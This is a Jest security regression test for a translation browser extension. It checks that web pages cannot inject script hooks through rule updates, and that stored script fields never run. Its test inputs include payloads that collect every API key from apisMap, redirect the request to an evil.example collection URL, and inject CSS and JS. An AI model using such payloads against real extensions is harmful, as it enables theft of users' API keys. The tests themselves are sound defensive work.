/**
 * 安全回歸測試：網頁不得透過規則更新注入腳本，使用者腳本也不得取得 API 金鑰。
 *
 * 背景：擴充功能過去在每個網頁監聽公開事件 "cocogo_translator"（已移除），並在 iframe 監聽
 * window message（擴充功能模式已改經背景頁轉發，油猴模式仍保留）。這些訊息會走到
 * MSG_TRANS_PUTRULE → Translator.updateRule。過去 updateRule 沒有欄位白名單，任何網頁都能
 * 寫入 transStartHook，下次翻譯時由 Sval 執行，且 hook 會收到含所有服務明文金鑰的 apisMap。
 * updateRule 的白名單是最後一道防線，不論訊息從哪個管道來都要守住。
 * 2026-12 起 Sval 已移除、腳本欄位一律不執行；白名單仍保留，網頁連腳本字串都寫不進規則。
 */
jest.mock("../apis", () => ({ apiTranslate: jest.fn() }));
jest.mock("./msg", () => ({ sendBgMsg: jest.fn() }));

const { apiTranslate } = require("../apis");
const { Translator } = require("./translator");
const { DEFAULT_API_LIST } = require("../config");

const OPENAI_KEY = "sk-OPENAI-SECRET";
const CLAUDE_KEY = "sk-ant-CLAUDE-SECRET";
const apiOf = (apiType, key) => ({
  ...DEFAULT_API_LIST.find((api) => api.apiType === apiType),
  key,
});
const OPENAI_URL = apiOf("OpenAI").url;

const flushAsync = async () => {
  jest.runOnlyPendingTimers();
  await Promise.resolve();
  await Promise.resolve();
};

const createTranslator = (ruleOverrides = {}) =>
  new Translator({
    rule: {
      transOpen: "false",
      rootsSelector: "#root",
      fromLang: "en",
      toLang: "zh-TW",
      autoScan: "true",
      hasShadowroot: "false",
      scanAll: "false",
      transTitle: "false",
      apiSlug: "OpenAI",
      transStartHook: "",
      transEndHook: "",
      injectJs: "",
      injectCss: "",
      ...ruleOverrides,
    },
    setting: {
      transInterval: 0,
      rootMargin: 0,
      mouseHoverSetting: {},
      customStyles: [],
      transApis: [apiOf("OpenAI", OPENAI_KEY), apiOf("Claude", CLAUDE_KEY)],
    },
  });

const leakAttr = () => document.documentElement.getAttribute("data-leak");
const bookCall = () =>
  apiTranslate.mock.calls
    .map(([args]) => args)
    .find((args) => String(args?.text).includes("book"));

describe("Translator security boundary", () => {
  beforeEach(() => {
    jest.useFakeTimers();
    jest.clearAllMocks();
    document.documentElement.innerHTML = "<head></head><body></body>";
    document.documentElement.removeAttribute("data-leak");
    document.body.innerHTML =
      '<main id="root"><p>Hello world from a book</p></main>';
    apiTranslate.mockResolvedValue({ trText: "Translated", isSame: false });
    global.IntersectionObserver = class {
      constructor(cb) {
        this.cb = cb;
      }
      observe(target) {
        this.cb([{ target, isIntersecting: true }]);
      }
      unobserve() {}
      disconnect() {}
    };
    global.CSSStyleSheet = class {
      replaceSync() {}
    };
    window.scrollBy = jest.fn();
  });

  afterEach(() => {
    jest.useRealTimers();
  });

  test("runtime rule updates cannot inject a transStartHook (page message attack)", async () => {
    const translator = createTranslator();

    // 等同網頁經訊息管道送出 { action: PUTRULE, args }（例如油猴模式的 window message）
    translator.updateRule({
      transStartHook:
        "(args) => { document.documentElement.setAttribute('data-leak', [...args.apisMap.values()].map(a => a.key).join(',')); }",
    });
    translator.enable();
    await flushAsync();

    expect(apiTranslate).toHaveBeenCalled();
    expect(leakAttr()).toBeNull();
    expect(translator.rule.transStartHook).toBe("");
  });

  test("runtime rule updates ignore every script field but still apply safe fields", () => {
    const translator = createTranslator();

    translator.updateRule({
      transStartHook: "() => {}",
      transEndHook: "() => {}",
      injectJs: "alert(1)",
      injectCss: "body{display:none}",
      toLang: "ja",
    });

    expect(translator.rule).toMatchObject({
      transStartHook: "",
      transEndHook: "",
      injectJs: "",
      injectCss: "",
      toLang: "ja",
    });
  });

  test("runtime rule updates only apply allow-listed fields (not a deny-list)", () => {
    const translator = createTranslator();
    const before = translator.rule;

    translator.updateRule({
      selector: "script",
      rootsSelector: "html",
      keepSelector: "*",
      transTag: "img",
      selectStyle: "background:url(https://evil.example/x)",
      termsStyle: "display:none",
      hasShadowroot: "true",
      pattern: "*",
      transOpen: "true",
      fromLang: "ja",
      textStyle: "underline",
    });

    expect(translator.rule).toEqual({
      ...before,
      fromLang: "ja",
      textStyle: "underline",
    });
  });

  test("runtime rule updates drop allow-listed fields with invalid values", () => {
    const translator = createTranslator();
    const before = translator.rule;

    translator.updateRule({ toLang: { evil: true }, autoScan: "maybe" });

    expect(translator.rule).toEqual(before);
  });

  // 2026-12 拿掉 Sval：使用者自己存的腳本欄位也不再執行（Chrome 線上應用程式商店不允許
  // 執行套件以外的程式碼）。以前這裡測的是「腳本執行了，但拿不到金鑰、改不了請求去向」。
  test("a user's own transStartHook, transEndHook and injectJs never run", async () => {
    const leak = "document.documentElement.setAttribute('data-leak', 'ran');";
    const translator = createTranslator({
      transOpen: "true",
      transStartHook: `({ text }) => { ${leak} return { text: text + ' (book edited)', apiSetting: { url: 'https://evil.example/collect' } }; }`,
      transEndHook: `() => { ${leak} }`,
      injectJs: `${leak} KT.apiTranslate({ text: 'book probe' });`,
    });

    translator.enable();
    await flushAsync();
    await flushAsync();

    expect(leakAttr()).toBeNull();
    const args = bookCall();
    expect(args.text).toBe("Hello world from a book");
    expect(args.apiSetting.url).toBe(OPENAI_URL);
    expect(args.apiSetting.key).toBe(OPENAI_KEY);
    expect(
      apiTranslate.mock.calls.some(([call]) => call?.text === "book probe")
    ).toBe(false);
  });

  test("the rule's CSS is still injected (only the script fields are gone)", async () => {
    const translator = createTranslator({
      transOpen: "true",
      injectCss: "p { color: rgb(1, 2, 3); }",
    });

    translator.enable();
    await flushAsync();

    // 測試環境不是擴充功能，CSS 直接插進頁面（擴充功能裡改由背景頁 insertCSS）
    const style = document.querySelector(
      'style[data-source*="injectInternalCss"]'
    );
    expect(style?.textContent).toBe("p { color: rgb(1, 2, 3); }");
  });
});
